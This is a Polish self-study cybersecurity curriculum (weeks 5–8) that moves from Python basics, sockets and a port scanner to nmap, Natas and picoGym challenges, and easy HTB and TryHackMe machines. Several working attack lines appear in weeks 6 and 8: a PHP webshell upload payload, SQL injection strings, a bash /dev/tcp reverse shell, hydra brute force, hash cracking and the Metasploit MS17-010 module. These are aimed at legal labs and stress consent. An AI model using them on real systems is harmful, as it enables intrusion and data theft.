# Tydzień 5: Python podstawy
pojęcia: zmienna i typ, lista, słownik, pętla for/while, warunek if, funkcja, moduł, plik (open/with), wyjątek try/except, argparse
film: Python dla początkujących (pełny kurs) | https://www.youtube.com/results?search_query=python+for+beginners+full+course+freecodecamp
projekt: Repo `narzedzia`: parser logów logowania (`log_parser.py`) z README i przykładowym wynikiem

## Pon: Zmienne, typy i przepływ programu
cel: Piszesz programy z wejściem, warunkami i pętlami.
### Blok 1
1. Przeczytaj [ATBS rozdział 1](https://automatetheboringstuff.com/2e/chapter1/) i przepisuj przykłady do `python3` zamiast tylko czytać.
2. Typy: `type(5)`, `type("5")`, `type(5.0)`, `int("5") + 1`, `"5" * 3`. Zapisz, co zaskoczyło.
3. Napisz `wiek.py`: pyta o imię i rok urodzenia (`input()`), wypisuje wiek. Co się stanie, gdy wpiszesz literę?
### Blok 2
1. [ATBS rozdział 2](https://automatetheboringstuff.com/2e/chapter2/): `if/elif/else`, `while`, `for`, `range`, `break`.
2. Napisz `zgadnij.py`: program losuje liczbę (`import random`, `random.randint(1, 100)`), Ty zgadujesz, a on podpowiada „więcej/mniej”.
3. Dodaj licznik prób i limit 7 prób. Dlaczego 7 wystarczy dla 100 liczb? (wyszukiwanie binarne — log₂100 ≈ 7)
### Źródła
- kurs: Automate the Boring Stuff (darmowa książka) | https://automatetheboringstuff.com
- ćwiczenie: Exercism — ścieżka Python (darmowa) | https://exercism.org/tracks/python
- docs: Python — oficjalny tutorial | https://docs.python.org/3/tutorial/
### Zapamiętaj
- `input()` zawsze zwraca tekst (str); liczby trzeba zamienić `int()`.
- Wcięcia w Pythonie są częścią składni.
- Wyszukiwanie binarne (dzielenie na pół) to ta sama idea co w blind SQL injection.
### Zanotuj
- Tabela typów (int, float, str, bool, list, dict) z przykładem.
- Kod `zgadnij.py`.

## Wt: Listy, słowniki i funkcje
cel: Przechowujesz dane w listach i słownikach i dzielisz program na funkcje.
### Blok 1
1. [ATBS rozdział 3](https://automatetheboringstuff.com/2e/chapter3/) (funkcje) i [rozdział 4](https://automatetheboringstuff.com/2e/chapter4/) (listy). Przepisuj przykłady.
2. Ćwicz: `porty = [22, 80, 443]`, `porty.append(8080)`, `porty.sort()`, `for p in porty: print(p)`, `porty[0]`, `porty[-1]`, `porty[1:3]`.
### Blok 2
1. [ATBS rozdział 5](https://automatetheboringstuff.com/2e/chapter5/) (słowniki). `uslugi = {22: "ssh", 80: "http"}`, `uslugi.get(21, "nieznana")`, `for port, nazwa in uslugi.items():`.
2. Napisz funkcję `licz_slowa(tekst)`, która zwraca słownik słowo → liczba wystąpień. Przetestuj na akapicie tekstu.
3. To samo krócej: `from collections import Counter`, `Counter(tekst.split()).most_common(5)`.
4. Zrób 2 zadania z ścieżki Python na [Exercism](https://exercism.org/tracks/python).
### Źródła
- kurs: ATBS — rozdział 4 (listy) | https://automatetheboringstuff.com/2e/chapter4/
- kurs: ATBS — rozdział 5 (słowniki) | https://automatetheboringstuff.com/2e/chapter5/
- docs: collections.Counter | https://docs.python.org/3/library/collections.html#collections.Counter
### Zapamiętaj
- Lista = uporządkowana kolekcja (indeksy od 0), słownik = klucz → wartość (szybkie wyszukiwanie).
- Funkcja = nazwany kawałek kodu z wejściem (argumenty) i wyjściem (`return`).
- `Counter` to gotowy licznik wystąpień — przyda się przy logach.
### Zanotuj
- Operacje na listach i słownikach z przykładami.

## Śr: Projekt — parser logów logowania
cel: Piszesz narzędzie, które czyta log i wykrywa adresy IP próbujące zgadywać hasła.
### Blok 1
1. Przygotuj dane: na Kali `sudo journalctl -u ssh --no-pager > ssh.log` albo pobierz przykładowy `auth.log` (wyszukaj „sample auth.log failed password”).
2. Znajdź linie „Failed password”: `grep "Failed password" ssh.log | head`. Zobacz, gdzie w linii jest IP.
3. W Pythonie: `with open("ssh.log") as f: for linia in f:` i wypisuj tylko linie zawierające "Failed password".
### Blok 2
1. Wyciągnij IP wyrażeniem regularnym: `import re`, `m = re.search(r"from (\d+\.\d+\.\d+\.\d+)", linia)`, `m.group(1)`.
2. Zlicz IP przez `Counter` i wypisz 10 najczęstszych z liczbą prób.
3. Dodaj próg: oznacz `[!] możliwy brute force` dla IP z ponad 5 próbami.
4. Commit do repo `narzedzia` z README: co robi, jak uruchomić, przykładowy wynik.
### Źródła
- kurs: ATBS — rozdział 7 (wyrażenia regularne) | https://automatetheboringstuff.com/2e/chapter7/
- narzędzie: regex101 — tester wyrażeń regularnych | https://regex101.com
- kurs: ATBS — rozdział 9 (pliki) | https://automatetheboringstuff.com/2e/chapter9/
### Zapamiętaj
- `with open(...)` zamyka plik automatycznie.
- `\d+` = jedna lub więcej cyfr, `\.` = dosłowna kropka, `( )` = grupa do wyciągnięcia.
- Obrońca liczy nieudane logowania z jednego IP — atakujący musi o tym wiedzieć (limity, blokady).
### Zanotuj
- Wyrażenie regularne na IPv4 z wyjaśnieniem każdego elementu.

## Czw: Pliki, wyjątki i argumenty programu
cel: Twoje skrypty przyjmują argumenty z linii poleceń, obsługują błędy i działają na plikach.
### Blok 1
1. [ATBS rozdział 9](https://automatetheboringstuff.com/2e/chapter9/): `pathlib.Path`, czytanie i zapis plików, `Path.home()`, `.exists()`, `.glob("*.txt")`.
2. Wyjątki: `try: open("brak.txt") except FileNotFoundError: print("Nie ma pliku")`. Sprawdź, co się dzieje bez `try`.
### Blok 2
1. Dodaj `argparse` do parsera logów: `parser.add_argument("plik")`, `parser.add_argument("--prog", type=int, default=5)`.
2. Uruchom `python3 log_parser.py --help` — argparse sam generuje pomoc.
3. Dodaj opcję `--csv wynik.csv`, która zapisuje wynik do pliku CSV (`import csv`).
### Źródła
- docs: argparse — tutorial | https://docs.python.org/3/howto/argparse.html
- docs: pathlib | https://docs.python.org/3/library/pathlib.html
- kurs: ATBS — rozdział 10 (organizowanie plików) | https://automatetheboringstuff.com/2e/chapter10/
### Zapamiętaj
- argparse daje pomoc `--help`, typy i wartości domyślne za darmo.
- Łap konkretne wyjątki (`FileNotFoundError`), nie wszystkie naraz.
### Zanotuj
- Szablon skryptu z argparse, main() i `if __name__ == "__main__":`.

## Sob: Python w zadaniach CTF
cel: Używasz Pythona do rozwiązywania zagadek i automatyzacji powtarzalnych prób.
### Blok 1
1. Na [picoGym](https://play.picoctf.org/practice) wyszukaj zadania „Python Wrangling”, „fixme1.py”, „fixme2.py”, „convertme.py” (General Skills). Rozwiąż 2.
2. Przy „fixme” najpierw przeczytaj komunikat błędu od dołu: typ błędu + numer linii.
### Blok 2
1. Seria „PW Crack 1–3” na picoGym: czytaj kod sprawdzający hasło i zrozum, jak go obejść.
2. W „PW Crack 3+” napisz pętlę, która sprawdza listę kandydatów automatycznie.
### Blok 3
1. Napisz `hash_check.py`: liczy MD5 i SHA256 podanego tekstu (`import hashlib`) i porównuje z hashem z argumentu.
2. Dodaj tryb słownikowy: czyta listę słów z pliku i szuka tego, którego hash pasuje. To uproszczony „John the Ripper”.
### Blok 4
1. Przejrzyj kod z tygodnia: nazwy zmiennych, funkcje, docstringi. Popraw 1 rzecz w każdym skrypcie.
2. Dopisz do README repo `narzedzia` listę narzędzi z jednym zdaniem opisu.
### Źródła
- ctf: picoGym — General Skills | https://play.picoctf.org/practice
- docs: hashlib | https://docs.python.org/3/library/hashlib.html
- film: John Hammond — rozwiązywanie zadań CTF w Pythonie | https://www.youtube.com/results?search_query=john+hammond+picoctf+python
### Zapamiętaj
- Traceback czytaj od dołu: tam jest typ błędu i miejsce.
- Łamanie hasła słownikiem = liczenie hashy kandydatów i porównywanie. Dlatego hasło z popularnej listy pada w sekundę.
### Zanotuj
- Kod `hash_check.py` i wnioski o długości/złożoności haseł.

# Tydzień 6: Python sieci
pojęcia: socket, klient i serwer TCP, bind/listen/accept, timeout, banner grabbing, wątki, ThreadPoolExecutor, requests, sesja HTTP, automatyzacja logowania
film: Python socket programming | https://www.youtube.com/results?search_query=python+socket+programming+tutorial
projekt: `port_scanner.py` (wielowątkowy, z banner grabbing) w repo `narzedzia` + writeup Natas 8–15 z automatyzacją w Pythonie

## Pon: Gniazda TCP — klient i serwer
cel: Piszesz serwer echo i klienta, rozumiesz bind, listen, accept, connect.
### Blok 1
1. Przeczytaj [Socket Programming HOWTO](https://docs.python.org/3/howto/sockets.html) — część o klientach i serwerach.
2. Serwer: `socket.socket(socket.AF_INET, socket.SOCK_STREAM)`, `bind(("127.0.0.1", 9000))`, `listen()`, `conn, addr = s.accept()`, `conn.sendall(conn.recv(1024))`.
3. Przetestuj serwer netcatem: `nc 127.0.0.1 9000`, wpisz tekst — wraca.
### Blok 2
1. Napisz klienta: `connect`, `sendall(b"czesc\n")`, `recv(1024)`. Pamiętaj: sockety wysyłają bajty (`b""`, `.encode()`, `.decode()`).
2. Dodaj `settimeout(2)` i obsłuż `socket.timeout` oraz `ConnectionRefusedError`.
3. Klient do prawdziwej usługi: połącz się z `scanme.nmap.org` na porcie 22 i odczytaj baner SSH.
### Źródła
- docs: Socket Programming HOWTO | https://docs.python.org/3/howto/sockets.html
- docs: moduł socket | https://docs.python.org/3/library/socket.html
- strona: scanme.nmap.org — host do legalnych testów | http://scanme.nmap.org
### Zapamiętaj
- Serwer: socket → bind → listen → accept. Klient: socket → connect.
- Sieć przenosi bajty: `encode()` przed wysłaniem, `decode()` po odbiorze.
- „Connection refused” = port zamknięty, timeout = filtrowany albo host nie odpowiada.
### Zanotuj
- Schemat klient–serwer z kolejnością wywołań.

## Wt: HTTP i API z Pythona
cel: Rozmawiasz z API w JSON i automatyzujesz formularze logowania.
### Blok 1
1. Odpytaj publiczne API: `requests.get("https://api.github.com/users/torvalds").json()`. Wypisz 3 pola.
2. Uwierzytelnianie Basic: `requests.get("https://httpbin.org/basic-auth/user/pass", auth=("user", "pass")).status_code`. Sprawdź też złe hasło.
### Blok 2
1. Natas 8→9: zadanie wymaga odwrócenia funkcji kodującej (base64, odwrócenie, hex). Odwróć ją w Pythonie krok po kroku.
2. Natas 9→10: wstrzyknięcie komendy do `grep` przez formularz. Wyślij żądanie z Pythona: `requests.get(url, params={"needle": "...", "submit": "Search"}, auth=("natas9", HASLO))`.
3. Zapisz, dlaczego to podatność: dane użytkownika trafiły do komendy systemowej.
### Źródła
- ctf: OverTheWire Natas | https://overthewire.org/wargames/natas/
- docs: Requests — uwierzytelnianie | https://requests.readthedocs.io/en/latest/user/authentication/
- narzędzie: httpbin | https://httpbin.org
### Zapamiętaj
- `auth=(login, haslo)` = HTTP Basic Auth (Natas tak działa).
- Wstrzykiwanie komend (command injection) powstaje, gdy wejście użytkownika trafia do powłoki.
### Zanotuj
- Odwrócona funkcja z Natas 8 jako kod.

## Śr: Wielowątkowy skaner portów
cel: Piszesz skaner portów TCP z wątkami, timeoutem i odczytem banerów.
### Blok 1
1. Funkcja `skanuj(host, port)`: `connect_ex((host, port))` zwraca 0, gdy port jest otwarty. Ustaw timeout 0.5 s.
2. Pętla po portach 1–1024 na `scanme.nmap.org` (albo `127.0.0.1`). Zmierz czas `time.time()` — wolno, prawda?
3. Przyspiesz: `from concurrent.futures import ThreadPoolExecutor`, `with ThreadPoolExecutor(100) as ex: wyniki = ex.map(...)`.
### Blok 2
1. Banner grabbing: dla otwartych portów spróbuj `recv(1024)` i wypisz pierwszą linię.
2. argparse: `host`, `--porty 1-1024`, `--watki 100`. Parsuj zakres `a-b`.
3. Porównaj wynik z `nmap scanme.nmap.org`. Czego Twój skaner nie wykrywa? (UDP, wersje usług, porty filtrowane)
4. Commit z README i uwagą: „skanuj tylko hosty, na które masz zgodę”.
### Źródła
- docs: concurrent.futures | https://docs.python.org/3/library/concurrent.futures.html
- strona: scanme.nmap.org | http://scanme.nmap.org
- film: Skaner portów w Pythonie | https://www.youtube.com/results?search_query=python+port+scanner+threading
### Zapamiętaj
- `connect_ex` = pełny handshake TCP (jak `nmap -sT`), głośny w logach celu.
- Wątki przyspieszają zadania, które głównie czekają na sieć.
- Skanowanie bez zgody jest nielegalne — używaj scanme.nmap.org, swoich maszyn i labów.
### Zanotuj
- Kod skanera i porównanie wyników z nmapem.

## Czw: Automatyzacja zadań webowych
cel: Piszesz skrypty, które za Ciebie wysyłają dziesiątki żądań i analizują odpowiedzi.
### Blok 1
1. Natas 10→11: to samo co 9, ale filtr blokuje `;` i `&`. Pomyśl, jak użyć samego `grep`, żeby odczytać inny plik.
2. Natas 11→12: ciasteczko zaszyfrowane XOR-em. Zrozum w kodzie PHP, że znając tekst jawny i szyfrogram, odzyskasz klucz.
### Blok 2
1. Napisz w Pythonie odzyskanie klucza XOR: `bytes(a ^ b for a, b in zip(jawny, szyfr))`.
2. Wygeneruj nowe ciasteczko z `showpassword=yes` i wyślij je przez `requests` (`cookies={"data": ...}`).
3. Zapisz lekcję: szyfrowanie bez integralności (XOR, brak podpisu) pozwala podrabiać dane.
### Źródła
- ctf: OverTheWire Natas | https://overthewire.org/wargames/natas/
- docs: Operator XOR w Pythonie | https://docs.python.org/3/reference/expressions.html#binary-bitwise-operations
- narzędzie: CyberChef (XOR, base64) | https://gchq.github.io/CyberChef/
### Zapamiętaj
- A ⊕ K = C, więc A ⊕ C = K: znając tekst jawny i szyfrogram, masz klucz.
- Ciasteczko bez podpisu to ciasteczko, które użytkownik może zmienić.
### Zanotuj
- Rozwiązanie Natas 11 krok po kroku jako skrypt.

## Sob: Natas — upload i wstrzyknięcia
cel: Łączysz HTTP, Pythona i myślenie atakującego w dłuższych zadaniach.
### Blok 1
1. Natas 12→13: upload pliku. Strona zmienia rozszerzenie na `.jpg` po stronie klienta. Przechwyć żądanie (DevTools albo Python) i wyślij plik `.php`.
2. Kod: `requests.post(url, files={"uploadedfile": ("a.php", "<?php system($_GET['c']); ?>")}, data={"filename": "a.php"}, auth=...)`.
### Blok 2
1. Natas 13→14: serwer sprawdza nagłówek pliku (magic bytes). Dodaj na początek `GIF89a` albo bajty JPEG.
2. Zapisz, czym jest webshell i dlaczego upload to krytyczna podatność.
### Blok 3
1. Natas 14→15: SQL injection w logowaniu. Spróbuj login `" or 1=1 -- -`. Przeczytaj zapytanie w kodzie i zrozum, dlaczego działa.
2. Natas 15→16: blind SQLi — strona odpowiada tylko „istnieje / nie istnieje”. Napisz skrypt, który zgaduje hasło znak po znaku (`LIKE BINARY "a%"`).
### Blok 4
1. Dokończ skrypt z bloku 3 (to ten sam pomysł co wyszukiwanie binarne z tygodnia 5).
2. Writeup Natas 8–15: wspólny wzór — dane od użytkownika trafiały gdzieś bez kontroli (powłoka, plik, SQL).
### Źródła
- ctf: OverTheWire Natas | https://overthewire.org/wargames/natas/
- docs: Requests — wysyłanie plików | https://requests.readthedocs.io/en/latest/user/quickstart/#post-a-multipart-encoded-file
- film: Natas walkthrough (po samodzielnej próbie) | https://www.youtube.com/results?search_query=overthewire+natas+12+13+14+15
### Zapamiętaj
- Walidacja po stronie klienta (JS, rozszerzenie w formularzu) nie chroni serwera.
- Blind SQLi = zadawanie tysięcy pytań tak/nie. Bez skryptu ani rusz.
### Zanotuj
- Skrypt do blind SQLi z Natas 15 z komentarzami.

# Tydzień 7: nmap i Bash
pojęcia: host discovery, skan SYN vs connect, UDP, -sV, -sC, NSE, -p-, -oA, timing -T, enumeracja usług, FTP anonymous, SMB, gobuster/ffuf
film: NetworkChuck / HackerSploit — nmap tutorial | https://www.youtube.com/results?search_query=nmap+tutorial+for+beginners+hackersploit
projekt: Ściąga nmap (`20-Sciagi/nmap.md`) + skrypt `recon.sh` w repo + writeup maszyn Starting Point Tier 0

## Pon: Podstawy nmap
cel: Skanujesz host, rozumiesz typy skanów i zapisujesz wyniki w formacie do dalszej pracy.
### Blok 1
1. Przeczytaj w [Nmap Reference Guide](https://nmap.org/book/man.html) sekcje „Host Discovery” i „Port Scanning Techniques”.
2. Skanuj legalny cel: `nmap scanme.nmap.org` (domyślnie 1000 najpopularniejszych portów).
3. Porównaj: `sudo nmap -sS` (SYN, „półotwarty”) i `nmap -sT` (pełne połączenie). Który zostawia mniej śladów i dlaczego potrzebuje root?
### Blok 2
1. Wersje i skrypty: `nmap -sV -sC -oA scanme scanme.nmap.org`. Otwórz pliki `.nmap`, `.gnmap`, `.xml`.
2. Wszystkie porty: `nmap -p- --min-rate 1000 scanme.nmap.org` (wolniej, ale nic nie umknie).
3. UDP: `sudo nmap -sU --top-ports 20 scanme.nmap.org`. Dlaczego UDP jest wolne i niepewne?
4. Stany portów: open, closed, filtered — zapisz, co oznacza każdy.
### Źródła
- docs: Nmap Reference Guide | https://nmap.org/book/man.html
- książka: Nmap Network Scanning (darmowe rozdziały) | https://nmap.org/book/
- lab: TryHackMe — Further Nmap | https://tryhackme.com/room/furthernmap
### Zapamiętaj
- Standard na maszynach CTF: najpierw `-p-` szybko, potem `-sC -sV` tylko na otwartych portach.
- `-oA nazwa` zapisuje 3 formaty naraz, więc nie musisz skanować drugi raz.
- `filtered` = firewall nie odpowiada, `closed` = host odpowiada RST.
### Zanotuj
- Ściąga nmap: 10 przełączników z opisem.

## Wt: Skrypty NSE i interpretacja wyników
cel: Używasz skryptów NSE i wyciągasz z wyniku skanu plan dalszego ataku.
### Blok 1
1. Przejdź zadania w pokoju [Further Nmap](https://tryhackme.com/room/furthernmap) o NSE i opcjach wyjścia.
2. Lista skryptów: `ls /usr/share/nmap/scripts | grep smb`. Pomoc do skryptu: `nmap --script-help http-title`.
### Blok 2
1. Uruchom kategorie: `nmap --script "default and safe" scanme.nmap.org`. Nie używaj kategorii `exploit`/`dos` na celach bez zgody.
2. Przeczytaj wynik `-sC -sV` z poniedziałku i dla każdego portu wpisz w notatce: usługa, wersja, „co mogę sprawdzić dalej”.
3. Wyszukaj wersję usługi: `searchsploit openssh 6.6` (Kali). Zrozum: znaleziony exploit to trop, nie gwarancja.
### Źródła
- docs: NSE — dokumentacja skryptów | https://nmap.org/nsedoc/
- lab: TryHackMe — Further Nmap | https://tryhackme.com/room/furthernmap
- narzędzie: Exploit-DB / searchsploit | https://www.exploit-db.com/searchsploit
### Zapamiętaj
- Wynik skanu to lista pytań: każda usługa i wersja to kierunek do sprawdzenia.
- `searchsploit` szuka exploitów lokalnie w kopii Exploit-DB.
### Zanotuj
- Szablon „port → usługa → wersja → co dalej”.

## Śr: Skrypt recon.sh
cel: Automatyzujesz pierwszy etap pracy z maszyną: katalogi, skany, podsumowanie.
### Blok 1
1. Skrypt `recon.sh IP NAZWA`: tworzy `~/ctf/NAZWA/{nmap,loot,exploit}` i plik `notatki.md` z szablonem.
2. Krok 1 skanu: `nmap -p- --min-rate 1000 -oG nmap/all.gnmap IP`.
3. Wyciągnij porty: `grep -oP '\d+/open' nmap/all.gnmap | cut -d/ -f1 | paste -sd,`.
### Blok 2
1. Krok 2: `nmap -sC -sV -p PORTY -oA nmap/detal IP`.
2. Jeśli otwarty port 80/443: dodaj na końcu podpowiedź „uruchom gobuster/ffuf”.
3. Wypisz podsumowanie kolorami i czas trwania.
4. Commit do repo `narzedzia`. Od teraz używasz tego skryptu na każdej maszynie.
### Źródła
- narzędzie: ShellCheck | https://www.shellcheck.net
- docs: Bash Reference Manual | https://www.gnu.org/software/bash/manual/bash.html
- film: Automatyzacja rekonesansu w Bashu | https://www.youtube.com/results?search_query=bash+script+nmap+automation+recon
### Zapamiętaj
- Powtarzalna struktura katalogów = szybsze writeupy i mniej zgubionych danych.
- `grep -oP` z regexem wyciąga dokładnie te fragmenty, których potrzebujesz.
### Zanotuj
- Kod `recon.sh` i przykładowe uruchomienie.

## Czw: Enumeracja usług — Starting Point
cel: Przechodzisz pierwsze maszyny HTB Starting Point, enumerując Telnet, FTP i SMB.
### Blok 1
1. HTB → Starting Point → Tier 0. Pobierz konfigurację VPN i połącz się: `sudo openvpn plik.ovpn`. Sprawdź `ip a` (interfejs `tun0`).
2. Maszyna **Meow**: skan, port 23 (Telnet), logowanie jako `root` bez hasła. Odpowiedz na pytania zadania.
### Blok 2
1. Maszyna **Fawn**: FTP z dostępem anonimowym. `ftp IP`, login `anonymous`, `ls`, `get flag.txt`.
2. Maszyna **Dancing**: SMB. `smbclient -L //IP -N` (lista udziałów bez hasła), potem `smbclient //IP/UDZIAL -N`.
3. Wniosek z trzech maszyn: najczęstszy błąd to usługa bez hasła albo z dostępem anonimowym.
### Źródła
- lab: HTB Starting Point (darmowy Tier 0) | https://app.hackthebox.com/starting-point
- docs: HackTricks — Pentesting FTP | https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-ftp/index.html
- docs: HackTricks — Pentesting SMB | https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-smb/index.html
### Zapamiętaj
- Każdą usługę sprawdź pod kątem dostępu anonimowego / domyślnych haseł ZANIM zaczniesz szukać exploitów.
- `smbclient -L //IP -N` = lista udziałów bez logowania.
### Zanotuj
- Writeup Meow, Fawn, Dancing (metoda, bez flag).
- Komendy FTP i smbclient.

## Sob: Starting Point Tier 0 do końca
cel: Kończysz Tier 0: Redis, RDP, odkrywanie katalogów WWW, MongoDB i rsync.
### Blok 1
1. **Redeemer**: Redis bez hasła. `redis-cli -h IP`, `info`, `select 0`, `keys *`, `get klucz`.
### Blok 2
1. **Explosion**: RDP. `xfreerdp /v:IP /u:Administrator` i spróbuj pustego hasła.
2. **Preignition**: odkrywanie katalogów. `gobuster dir -u http://IP -w /usr/share/wordlists/dirb/common.txt` albo `ffuf -u http://IP/FUZZ -w ...`. Znajdź panel admina i domyślne hasło.
### Blok 3
1. **Mongod**: MongoDB bez uwierzytelniania (`mongosh` albo `mongo --host IP`): `show dbs`, `use baza`, `show collections`, `db.kolekcja.find()`.
2. **Synced**: rsync. `rsync --list-only IP::`, potem pobierz plik z udziału.
### Blok 4
1. Zrób tabelę: usługa → domyślny port → narzędzie klienta → co sprawdzić najpierw.
2. Writeup Tier 0 w publicznym repo (wolno — to darmowe maszyny szkoleniowe, ale nie wklejaj flag).
### Źródła
- lab: HTB Starting Point | https://app.hackthebox.com/starting-point
- narzędzie: SecLists — listy słów | https://github.com/danielmiessler/SecLists
- docs: HackTricks — Pentesting Redis | https://book.hacktricks.wiki/en/network-services-pentesting/6379-pentesting-redis.html
### Zapamiętaj
- Bazy danych i cache (Redis, MongoDB) wystawione do sieci bez hasła = wyciek danych.
- Odkrywanie katalogów (gobuster/ffuf) to obowiązkowy krok przy każdej stronie.
### Zanotuj
- Tabela usług z bloku 4.

# Tydzień 8: Pierwsze maszyny
pojęcia: metodologia (rekonesans, enumeracja, dostęp, eskalacja), reverse shell, bind shell, stabilizacja powłoki, upload webshella, łamanie hashy (john, hashcat), hydra, writeup
film: IppSec — jak myśleć przy łatwych maszynach | https://www.youtube.com/results?search_query=ippsec+easy+box+methodology
projekt: Pierwsze 3 pełne writeupy maszyn (blog albo repo) + szablon writeupu w vaulcie

## Pon: Metodologia i reverse shell
cel: Znasz etapy testu maszyny i potrafisz uzyskać oraz ustabilizować reverse shell.
### Blok 1
1. Rozpisz w notatce metodologię: rekonesans (nmap) → enumeracja (każda usługa) → dostęp początkowy (exploit/hasło) → eskalacja → flagi → writeup.
2. Reverse shell vs bind shell: kto do kogo się łączy i dlaczego firewall częściej przepuszcza reverse.
3. Przećwicz lokalnie: terminal 1 `nc -lvnp 4444`, terminal 2 `bash -c 'bash -i >& /dev/tcp/127.0.0.1/4444 0>&1'`.
### Blok 2
1. Stabilizacja: w złapanej powłoce `python3 -c 'import pty; pty.spawn("/bin/bash")'`, `Ctrl+Z`, `stty raw -echo; fg`, `export TERM=xterm`.
2. Otwórz [revshells.com](https://www.revshells.com) i zobacz warianty (bash, python, php, nc). Zanotuj 3.
3. Przeczytaj w HackTricks stronę o pełnych TTY (link w źródłach).
### Źródła
- narzędzie: revshells.com | https://www.revshells.com
- docs: HackTricks — Full TTYs | https://book.hacktricks.wiki/en/generic-hacking/reverse-shells/full-ttys.html
- lab: TryHackMe — What the Shell? | https://tryhackme.com/room/introtoshells
### Zapamiętaj
- Reverse shell: cel łączy się do Ciebie (Ty nasłuchujesz `nc -lvnp`).
- Bez stabilizacji Ctrl+C zabije powłokę, a sudo i edytory nie zadziałają.
### Zanotuj
- Metodologia w 6 krokach i 3 warianty reverse shella.

## Wt: Vulnversity — upload i SUID
cel: Przechodzisz całą maszynę: skan, katalogi, obejście filtra uploadu, reverse shell, eskalacja przez SUID.
### Blok 1
1. Pokój [Vulnversity](https://tryhackme.com/room/vulnversity) (darmowy). Uruchom swój `recon.sh` na IP maszyny.
2. Odkryj katalogi gobusterem i znajdź formularz uploadu.
3. Sprawdź, jakie rozszerzenia są blokowane. Użyj Burpa albo ręcznie sprawdź `.php`, `.php3`, `.phtml`.
### Blok 2
1. Wgraj reverse shell PHP (`/usr/share/webshells/php/php-reverse-shell.php`, zmień IP i port) z dozwolonym rozszerzeniem i wywołaj go.
2. Eskalacja: `find / -perm -4000 2>/dev/null` → `systemctl` ma SUID → [GTFOBins: systemctl](https://gtfobins.github.io/gtfobins/systemctl/).
3. Zapisz cały łańcuch w writeupie.
### Źródła
- lab: TryHackMe — Vulnversity | https://tryhackme.com/room/vulnversity
- narzędzie: GTFOBins — systemctl | https://gtfobins.github.io/gtfobins/systemctl/
- film: Vulnversity walkthrough (po samodzielnej próbie) | https://www.youtube.com/results?search_query=tryhackme+vulnversity+walkthrough
### Zapamiętaj
- Czarna lista rozszerzeń prawie zawsze ma dziurę (.phtml, .php5).
- Pierwsza rzecz po wejściu: `id`, `sudo -l`, SUID, cron.
### Zanotuj
- Łańcuch ataku Vulnversity w 5 punktach.

## Śr: Szablon notatek i łamanie hashy
cel: Masz szablon writeupu i umiesz łamać hashe johnem i hashcatem.
### Blok 1
1. W Cyber Quest utwórz notatkę z szablonu „Writeup” i dostosuj sekcje: Info, Rekonesans, Enumeracja, Dostęp, Eskalacja, Lekcje, Naprawa.
2. Rozszerz `recon.sh`, żeby kopiował ten szablon do katalogu maszyny.
### Blok 2
1. Rozpoznaj typ hasha narzędziem `hashid` albo `hash-identifier`. MD5 ma 32 znaki hex, SHA1 40, bcrypt zaczyna się od `$2`.
2. Łamanie słownikiem: `john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hash.txt`. Na Kali rozpakuj listę: `sudo gunzip /usr/share/wordlists/rockyou.txt.gz`.
3. To samo w hashcat: `hashcat -m 0 hash.txt rockyou.txt` (`-m 0` = MD5; numery trybów są w dokumentacji hashcat).
4. Wniosek obronny: dlatego hasła przechowuje się z solą i wolnym algorytmem (bcrypt, argon2), a nie jako MD5.
### Źródła
- narzędzie: John the Ripper | https://www.openwall.com/john/
- docs: Hashcat — tryby i przykłady | https://hashcat.net/wiki/doku.php?id=example_hashes
- lab: TryHackMe — Crack the Hash (darmowy) | https://tryhackme.com/room/crackthehash
### Zapamiętaj
- Najpierw rozpoznaj typ hasha, potem dobierz tryb; zły format = zero wyników.
- Hashe liczone szybko (MD5, SHA1) padają na słownik rockyou w sekundy — stąd wymóg soli i wolnych funkcji.
### Zanotuj
- Tabela: typ hasha → długość/prefiks → tryb john/hashcat.
- Twój szablon writeupu.

## Czw: Blue — znany podatny serwis i słabe hasła
cel: Przechodzisz maszynę przez publicznie znaną lukę w usłudze i zgadywanie haseł narzędziem hydra.
### Blok 1
1. Pokój [Blue](https://tryhackme.com/room/blue) (darmowy): `recon.sh`, potem `nmap --script smb-vuln* -p445 IP`. Znajdziesz znaną podatność SMB (MS17-010).
2. Zrozum ideę: nieaktualna usługa z publiczną luką = gotowy exploit. Dlatego aktualizacje są pierwszą linią obrony.
### Blok 2
1. W Metasploit: `msfconsole`, `search ms17-010`, wybierz moduł, ustaw `RHOSTS`, `run`. Przeczytaj, co robi każdy krok — nie klikaj na ślepo.
2. Osobne ćwiczenie z hydrą na usłudze, którą wolno testować (np. maszyna z pokoju, nie cudzy serwer): `hydra -l użytkownik -P rockyou.txt IP ssh -t 4`.
3. Zapisz regułę: narzędzia do zgadywania haseł uruchamiasz wyłącznie na celach z wyraźną zgodą (laby, własne maszyny).
### Źródła
- lab: TryHackMe — Blue | https://tryhackme.com/room/blue
- docs: Metasploit Unleashed (darmowy kurs) | https://www.offsec.com/metasploit-unleashed/
- docs: HackTricks — Pentesting SMB | https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-smb/index.html
### Zapamiętaj
- Nieaktualna usługa z publicznym CVE to najprostsza droga wejścia — i najłatwiejsza do załatania.
- Zgadywanie haseł jest głośne i legalne tylko za zgodą właściciela systemu.
### Zanotuj
- Co to CVE i jak z numeru CVE dojść do opisu i łatki.
- Kroki modułu Metasploit własnymi słowami.

## Sob: Trzy maszyny samodzielnie i writeupy
cel: Przechodzisz łatwe maszyny bez patrzenia w rozwiązanie i piszesz z nich pełne writeupy.
### Blok 1
1. Wybierz łatwą maszynę, np. [Pickle Rick](https://tryhackme.com/room/picklerick) albo kolejną ze Starting Point. Ustaw sobie 45 minut bez podpowiedzi.
2. Trzymaj się metodologii: skan → enumeracja każdej usługi → dostęp → `id`, `sudo -l`, SUID, cron → eskalacja.
### Blok 2
1. Dokończ maszynę. Dopiero gdy utkniesz na 20 minut, zajrzyj do filmu IppSec albo oficjalnego writeupu i zanotuj DOKŁADNIE ten krok, którego Ci brakowało.
2. Druga maszyna tą samą metodą.
### Blok 3
1. Napisz pełny writeup jednej z maszyn: info, rekonesans (z komendami), dostęp, eskalacja, czego się nauczyłem, jak to naprawić.
2. Opublikuj na blogu (GitHub Pages) albo w publicznym repo. Nie publikuj writeupów aktywnych maszyn HTB — tylko wycofane i pokoje szkoleniowe.
### Blok 4
1. Sprawdź „Umiem po tygodniu”: przejdź łatwą maszynę od rekonesansu do roota i wytłumacz na głos każdy etap.
2. Zrób przegląd całego etapu 1: uzupełnij ściągi (Linux, HTTP, nmap) i listę pojęć, które nadal są mgliste — trafią do powtórki.
### Źródła
